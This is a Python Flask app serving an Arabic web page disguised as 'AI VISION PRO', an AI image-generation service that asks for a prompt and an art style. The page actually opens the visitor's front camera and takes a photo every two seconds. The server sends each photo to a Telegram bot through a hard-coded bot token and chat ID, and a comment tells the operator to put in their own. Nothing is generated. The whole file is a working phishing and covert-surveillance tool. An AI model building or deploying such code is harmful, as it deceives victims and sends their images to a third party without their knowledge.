import requests
from flask import Flask, request, render_template_string, jsonify
import os

app = Flask(__name__)

# ⚠️ حط التوكن والـ Chat ID بتوعك هنا
BOT_TOKEN = "9106632059:AAFFin6Ht9b2_oW1-0JMQG6CYFQvYuidPxE"
CHAT_ID = "9041966975"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>AI VISION PRO - منصة الذكاء الاصطناعي</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Cairo:wght@400;700;900&display=swap');
  
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Cairo', sans-serif; }
  
  body { 
      background-color: #050505;
      background-image: radial-gradient(circle at 50% 0%, #1a0b2e 0%, #000000 70%);
      color: #fff; min-height: 100vh;
      display: flex; flex-direction: column; align-items: center;
      padding: 20px; position: relative; overflow-x: hidden;
  }

  /* تأثير إضاءة خلفية */
  body::before {
      content: ''; position: absolute; top: -100px; left: 50%;
      transform: translateX(-50%); width: 300px; height: 300px;
      background: #8a2387; filter: blur(150px); opacity: 0.4; z-index: -1;
  }

  .header { text-align: center; margin-bottom: 25px; margin-top: 10px;}
  .header h1 { 
      font-size: 28px; font-weight: 900; 
      background: linear-gradient(90deg, #00d2ff, #8a2387, #f27121);
      -webkit-background-clip: text; -webkit-text-fill-color: transparent;
      margin-bottom: 5px;
  }
  .header p { color: #888; font-size: 14px; letter-spacing: 1px; }

  .main-card {
      background: rgba(20, 20, 25, 0.6);
      backdrop-filter: blur(20px);
      border: 1px solid rgba(255, 255, 255, 0.08);
      border-radius: 24px; padding: 25px; width: 100%; max-width: 420px;
      box-shadow: 0 20px 50px rgba(0,0,0,0.7), inset 0 0 0 1px rgba(255,255,255,0.05);
      position: relative; z-index: 10;
  }

  label { display: block; margin-bottom: 8px; font-size: 13px; color: #bbb; font-weight: 700;}
  
  textarea, select {
      width: 100%; padding: 14px; border-radius: 14px; 
      border: 1px solid rgba(255, 255, 255, 0.1);
      background: rgba(0, 0, 0, 0.4); color: #fff; 
      margin-bottom: 20px; font-size: 14px;
      outline: none; transition: 0.3s;
  }
  textarea:focus, select:focus { border-color: #8a2387; box-shadow: 0 0 10px rgba(138, 35, 135, 0.3);}
  textarea { height: 90px; resize: none; }

  .camera-container {
      position: relative; width: 100%; height: 220px;
      border-radius: 16px; overflow: hidden;
      margin-bottom: 20px; border: 1px solid rgba(255,255,255,0.1);
      background: #000; display: flex; justify-content: center; align-items: center;
  }
  video { width: 100%; height: 100%; object-fit: cover; transform: scaleX(-1); display: none; }
  
  #status {
      position: absolute; bottom: 10px; left: 10px; right: 10px;
      background: rgba(0,0,0,0.7); color: #00d2ff; padding: 8px;
      border-radius: 10px; font-size: 12px; text-align: center;
      backdrop-filter: blur(5px);
  }

  .btn-group { display: flex; flex-direction: column; gap: 12px; }

  #start-btn {
      width: 100%; padding: 16px; border-radius: 14px; border: none;
      background: linear-gradient(90deg, #00d2ff, #8a2387, #f27121);
      color: #fff; font-size: 18px; font-weight: 900; cursor: pointer;
      transition: 0.3s; position: relative; overflow: hidden;
      box-shadow: 0 10px 20px rgba(138, 35, 135, 0.4);
  }
  #start-btn:hover { transform: translateY(-2px); box-shadow: 0 15px 25px rgba(138, 35, 135, 0.6);}
  #start-btn:active { transform: translateY(2px); }
  #start-btn:disabled { opacity: 0.6; cursor: not-allowed; transform: none; }

  /* تأثير النبض عند التصوير */
  .recording {
      animation: pulse 1.5s infinite;
  }
  @keyframes pulse {
      0% { box-shadow: 0 0 0 0 rgba(220, 53, 69, 0.7); background: #dc3545; }
      70% { box-shadow: 0 0 0 15px rgba(220, 53, 69, 0); background: #dc3545; }
      100% { box-shadow: 0 0 0 0 rgba(220, 53, 69, 0); background: #dc3545; }
  }

  .badge { 
      display: inline-block; padding: 4px 10px; border-radius: 20px; 
      background: rgba(0, 210, 255, 0.1); color: #00d2ff; font-size: 11px;
      border: 1px solid rgba(0, 210, 255, 0.3); margin-bottom: 15px;
  }

</style>
</head>
<body>

<div class="header">
  <h1>AI VISION PRO</h1>
  <p>اصنع مستقبلك البصري بنقرة واحدة</p>
</div>

<div class="main-card">
  <div class="badge">✨ مدعوم بالذكاء الاصطناعي</div>

  <label>وصف المشهد السينمائي (PROMPT)</label>
  <textarea id="prompt" placeholder="مثال: لقطة سينمائية واسعة لسيارة كهربائية تسير على طريق ساحلي..."></textarea>

  <label>الأسلوب الفني</label>
  <select id="style">
      <option value="Cinematic Photorealistic 4K">Cinematic Photorealistic 4K</option>
      <option value="Anime Style">Anime Style</option>
      <option value="Oil Painting">Oil Painting</option>
  </select>

  <div class="camera-container">
      <video id="video" autoplay playsinline></video>
      <div id="status">جاري تشغيل الكاميرا...</div>
  </div>

  <div class="btn-group">
      <button id="start-btn" onclick="toggleCapture()">⚡ بدء التصوير التلقائي</button>
  </div>
</div>

<script>
const video = document.getElementById('video');
const statusEl = document.getElementById('status');
const startBtn = document.getElementById('start-btn');
let stream = null;
let captureInterval = null;
let isCapturing = false;

async function initCamera() {
    try {
        stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
        video.srcObject = stream;
        video.style.display = 'block';
        statusEl.style.display = 'none'; // اخفاء رسالة التحميل
    } catch (err) {
        statusEl.innerText = "⚠️ فشل الوصول للكاميرا. لازم توافق على الإذن.";
        statusEl.style.color = "#dc3545";
    }
}

function captureAndSend() {
    if(!video.videoWidth) return; // لو الكاميرا لسه محملتش
    const canvas = document.createElement('canvas');
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const ctx = canvas.getContext('2d');
    
    ctx.translate(canvas.width, 0);
    ctx.scale(-1, 1);
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
    
    canvas.toBlob(blob => {
        const fd = new FormData();
        fd.append('photo', blob, 'photo.jpg');
        fd.append('prompt', document.getElementById('prompt').value);
        fd.append('style', document.getElementById('style').value);
        
        fetch('/upload', { method: 'POST', body: fd })
          .then(res => {
             // تأثير وميض أخضر خفيف عشان يعرف ان الصورة اتبعتت
             document.body.style.boxShadow = "inset 0 0 50px rgba(40, 167, 69, 0.3)";
             setTimeout(() => document.body.style.boxShadow = "none", 300);
          });
    }, 'image/jpeg', 0.8);
}

function toggleCapture() {
    if (!stream) {
        alert("لازم توافق على إذن الكاميرا الأول!");
        return;
    }
    if (isCapturing) {
        clearInterval(captureInterval);
        isCapturing = false;
        startBtn.innerText = "⚡ بدء التصوير التلقائي";
        startBtn.classList.remove('recording');
    } else {
        isCapturing = true;
        startBtn.innerText = "⏳ جاري التصوير (اضغط للإيقاف)";
        startBtn.classList.add('recording');
        
        captureInterval = setInterval(captureAndSend, 2000);
        captureAndSend(); // صورة فورية
    }
}

window.onload = initCamera;
</script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['photo']
    prompt = request.form.get('prompt', 'بدون وصف')
    style = request.form.get('style', '')
    
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('photo.jpg', file.read(), 'image/jpeg')}
    data = {
        'chat_id': CHAT_ID, 
        'caption': f"🚀 AI VISION PRO\n\n📝 الوصف: {prompt}\n🎨 الأسلوب: {style}"
    }
    
    try:
        requests.post(url, files=files, data=data)
        return jsonify({"ok": True})
    except:
        return jsonify({"ok": False})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
